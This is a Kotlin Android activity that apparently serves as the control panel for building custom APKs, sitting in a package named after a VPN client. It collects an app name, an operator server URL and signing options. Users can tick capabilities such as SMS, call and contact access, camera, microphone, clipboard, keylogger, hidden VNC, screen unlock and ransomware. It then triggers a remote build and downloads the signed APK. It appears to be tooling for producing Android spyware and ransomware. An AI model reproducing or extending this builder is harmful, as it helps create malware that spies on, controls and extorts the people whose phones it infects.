package org.amnezia.awg.activity

import android.content.res.ColorStateList
import android.os.Bundle
import android.os.Environment
import android.text.InputType
import android.view.View
import android.view.ViewGroup
import android.widget.CheckBox
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.Toast
import androidx.lifecycle.lifecycleScope
import com.google.android.material.button.MaterialButton
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import kotlinx.coroutines.withContext
import org.amnezia.awg.util.GoloAiAccount
import org.json.JSONObject
import java.io.File
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale

class BuilderActivity : SiteBaseActivity() {

    private lateinit var serverUrlField: EditText
    private lateinit var appNameField: EditText
    private lateinit var homePageField: EditText
    private lateinit var aliasField: EditText
    private lateinit var infoText: android.widget.TextView
    private lateinit var progressBox: LinearLayout
    private lateinit var buildButton: MaterialButton
    private lateinit var downloadButton: MaterialButton
    private lateinit var v1Check: CheckBox
    private lateinit var v2Check: CheckBox
    private lateinit var v3Check: CheckBox
    private lateinit var v31Check: CheckBox
    private val capabilityChecks = LinkedHashMap<String, CheckBox>()
    private var pollJob: Job? = null

    private val buildSteps = listOf("checking", "configuring", "patching", "signing")

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        title = "Builder"
        if (!requireLogin()) return
        val scroll = pageScroll()
        val content = scroll.getChildAt(0) as LinearLayout
        content.addView(headerCard("Builder", "Сборка APK с вашими настройками"))
        content.addView(formCard())
        content.addView(progressCard())
        setContentView(scroll)
        loadServerUrl()
    }

    override fun onDestroy() {
        pollJob?.cancel()
        super.onDestroy()
    }

    private fun check(label: String, checked: Boolean = true): CheckBox = CheckBox(this).apply {
        text = label
        textSize = 13f
        setTextColor(pal.textPrimary)
        buttonTintList = ColorStateList.valueOf(pal.accent)
        isChecked = checked
    }

    private fun formCard(): LinearLayout {
        val card = cardLayout()
        card.addView(sectionTitle("СЕРВЕР"))
        infoText = textView("Загрузка данных сервера...", 12f, pal.textSecondary)
        card.addView(infoText)

        card.addView(sectionTitle("ПАРАМЕТРЫ СБОРКИ"))
        appNameField = field("Название приложения", InputType.TYPE_CLASS_TEXT)
        appNameField.setText("GOLOAi")
        serverUrlField = field("URL сервера (http:// или https://)", InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_URI)
        homePageField = field("Домашняя страница", InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_URI)
        homePageField.setText("https://google.com")
        card.addView(appNameField)
        card.addView(serverUrlField)
        card.addView(homePageField)

        card.addView(sectionTitle("ПОДПИСЬ APK"))
        v1Check = check("v1 (JAR signing)")
        v2Check = check("v2 (APK Signature Scheme v2)")
        v3Check = check("v3 (APK Signature Scheme v3)")
        v31Check = check("v3.1", checked = false)
        card.addView(v1Check)
        card.addView(v2Check)
        card.addView(v3Check)
        card.addView(v31Check)
        aliasField = field("Alias ключа v1 (по умолчанию CERT)", InputType.TYPE_CLASS_TEXT)
        aliasField.setText("CERT")
        card.addView(aliasField)

        card.addView(sectionTitle("ВОЗМОЖНОСТИ"))
        for (key in CAPABILITIES) {
            val box = check(key)
            capabilityChecks[key] = box
            card.addView(box)
        }

        buildButton = primaryButton(View.generateViewId(), "Собрать APK") { startBuild() }
        buildButton.layoutParams = LinearLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT,
            ViewGroup.LayoutParams.WRAP_CONTENT
        ).apply { topMargin = dp(12) }
        card.addView(buildButton)
        return card
    }

    private fun progressCard(): LinearLayout {
        val card = cardLayout()
        card.addView(sectionTitle("СБОРКА"))
        progressBox = LinearLayout(this).apply { orientation = LinearLayout.VERTICAL }
        progressBox.addView(textView("Сборка ещё не запускалась", 13f, pal.textSecondary))
        card.addView(progressBox)

        downloadButton = secondaryButton(View.generateViewId(), "Скачать APK") { downloadApk() }
        downloadButton.isEnabled = false
        card.addView(downloadButton)
        return card
    }

    private fun loadServerUrl() {
        lifecycleScope.launch {
            try {
                val info = withContext(Dispatchers.IO) { GoloAiAccount.fetchBuilderServerUrl(this@BuilderActivity) }
                val detected = info.optString("detected")
                val lanIp = info.optString("lanIp")
                val port = info.optInt("port")
                val protocol = info.optString("protocol")
                val alternatives = info.optJSONArray("alternatives")
                val showServerUrl = info.optBoolean("showServerUrl", true)
                val lines = ArrayList<String>()
                lines.add("Определён: ${detected.ifEmpty { "—" }}")
                if (lanIp.isNotEmpty()) lines.add("LAN IP: $lanIp · порт: $port · протокол: $protocol")
                lines.add("Показывать URL сервера в приложении: ${if (showServerUrl) "да" else "нет"}")
                if (alternatives != null && alternatives.length() > 0) {
                    val list = ArrayList<String>()
                    for (i in 0 until alternatives.length()) list.add(alternatives.optString(i))
                    lines.add("Варианты: ${list.joinToString(", ")}")
                }
                infoText.text = lines.joinToString("\n")
                if (serverUrlField.text.isNullOrEmpty()) serverUrlField.setText(detected)
            } catch (e: Throwable) {
                infoText.text = "Не удалось получить данные сервера: ${e.message ?: "ошибка"}"
            }
        }
    }

    private fun startBuild() {
        val appName = appNameField.text.toString().trim()
        val serverUrl = serverUrlField.text.toString().trim()
        val homeUrl = homePageField.text.toString().trim()
        if (appName.isEmpty() || serverUrl.isEmpty() || homeUrl.isEmpty()) {
            Toast.makeText(this, "Заполните название, URL сервера и домашнюю страницу", Toast.LENGTH_LONG).show()
            return
        }
        val fields = LinkedHashMap<String, String>()
        fields["serverUrl"] = serverUrl
        fields["homePageUrl"] = homeUrl
        fields["appName"] = appName
        fields["v1Enabled"] = v1Check.isChecked.toString()
        fields["v2Enabled"] = v2Check.isChecked.toString()
        fields["v3Enabled"] = v3Check.isChecked.toString()
        fields["v31Enabled"] = v31Check.isChecked.toString()
        fields["v1Alias"] = aliasField.text.toString().trim().ifEmpty { "CERT" }
        for ((key, box) in capabilityChecks) fields["cap_$key"] = box.isChecked.toString()

        buildButton.isEnabled = false
        downloadButton.isEnabled = false
        progressBox.removeAllViews()
        progressBox.addView(textView("Запуск сборки...", 13f, pal.textSecondary))
        lifecycleScope.launch {
            try {
                withContext(Dispatchers.IO) { GoloAiAccount.startBuilderBuild(this@BuilderActivity, fields) }
                pollStatus()
            } catch (e: Throwable) {
                buildButton.isEnabled = true
                renderProgress(null, e.message ?: "Ошибка запуска сборки")
            }
        }
    }

    private fun pollStatus() {
        pollJob?.cancel()
        pollJob = lifecycleScope.launch {
            while (isActive) {
                val status = try {
                    withContext(Dispatchers.IO) { GoloAiAccount.fetchBuilderStatus(this@BuilderActivity) }
                } catch (e: Throwable) {
                    renderProgress(null, e.message ?: "Ошибка получения статуса")
                    buildButton.isEnabled = true
                    return@launch
                }
                renderProgress(status, null)
                if (status != null) {
                    val complete = status.optBoolean("complete")
                    val error = status.optString("error")
                    if (complete || error.isNotEmpty()) {
                        buildButton.isEnabled = true
                        downloadButton.isEnabled = complete && error.isEmpty()
                        return@launch
                    }
                }
                delay(2000)
            }
        }
    }

    private fun renderProgress(status: JSONObject?, error: String?) {
        progressBox.removeAllViews()
        if (error != null) {
            progressBox.addView(textView(error, 12f, pal.textSecondary))
            return
        }
        if (status == null) {
            progressBox.addView(textView("Ожидание сборки...", 12f, pal.textSecondary))
            return
        }
        val step = status.optString("step")
        val message = status.optString("message")
        val complete = status.optBoolean("complete")
        val buildError = status.optString("error")
        val appName = status.optString("appName")
        val time = status.optString("time")

        val stepIndex = buildSteps.indexOf(step)
        val percent = when {
            complete -> 100
            stepIndex >= 0 -> Math.round(((stepIndex + 0.5) / buildSteps.size) * 100).toInt()
            else -> 0
        }
        val stepLabel = when (step) {
            "checking" -> "Проверка окружения"
            "configuring" -> "Настройка APK"
            "patching" -> "Патчинг конфигурации"
            "signing" -> "Подпись APK"
            else -> step
        }
        val title = when {
            buildError.isNotEmpty() -> "Ошибка"
            complete -> "Готово"
            else -> stepLabel.ifEmpty { "Сборка" }
        }
        progressBox.addView(textView("$title · $percent%", 14f, pal.textPrimary, bold = true))
        progressBox.addView(progressBar(percent))
        if (message.isNotEmpty()) progressBox.addView(textView(message, 12f, pal.textSecondary))
        if (buildError.isNotEmpty()) progressBox.addView(textView(buildError, 12f, pal.textSecondary))
        if (appName.isNotEmpty()) progressBox.addView(textView("Приложение: $appName", 11f, pal.textSecondary))
        if (time.isNotEmpty()) progressBox.addView(textView("Обновлено: ${formatDateTime(time)}", 11f, pal.textSecondary))
    }

    private fun downloadApk() {
        downloadButton.isEnabled = false
        downloadButton.text = "Скачивание..."
        lifecycleScope.launch {
            try {
                val bytes = withContext(Dispatchers.IO) { GoloAiAccount.downloadBuiltApk(this@BuilderActivity) }
                val dir = getExternalFilesDir(Environment.DIRECTORY_DOWNLOADS) ?: filesDir
                val name = "GOLOAi-built-${SimpleDateFormat("yyyyMMdd-HHmmss", Locale.US).format(Date())}.apk"
                val file = File(dir, name)
                withContext(Dispatchers.IO) { file.writeBytes(bytes) }
                Toast.makeText(this@BuilderActivity, "APK сохранён: ${file.absolutePath}", Toast.LENGTH_LONG).show()
            } catch (e: Throwable) {
                Toast.makeText(this@BuilderActivity, e.message ?: "Ошибка скачивания", Toast.LENGTH_LONG).show()
            } finally {
                downloadButton.isEnabled = true
                downloadButton.text = "Скачать APK"
            }
        }
    }

    companion object {
        private val CAPABILITIES = listOf(
            "sms", "calls", "contacts", "apps", "location", "camera", "mic", "files",
            "notifications", "clipboard", "wifi", "keylogger", "hvnc", "unlock", "ransome", "visibility"
        )
    }
}
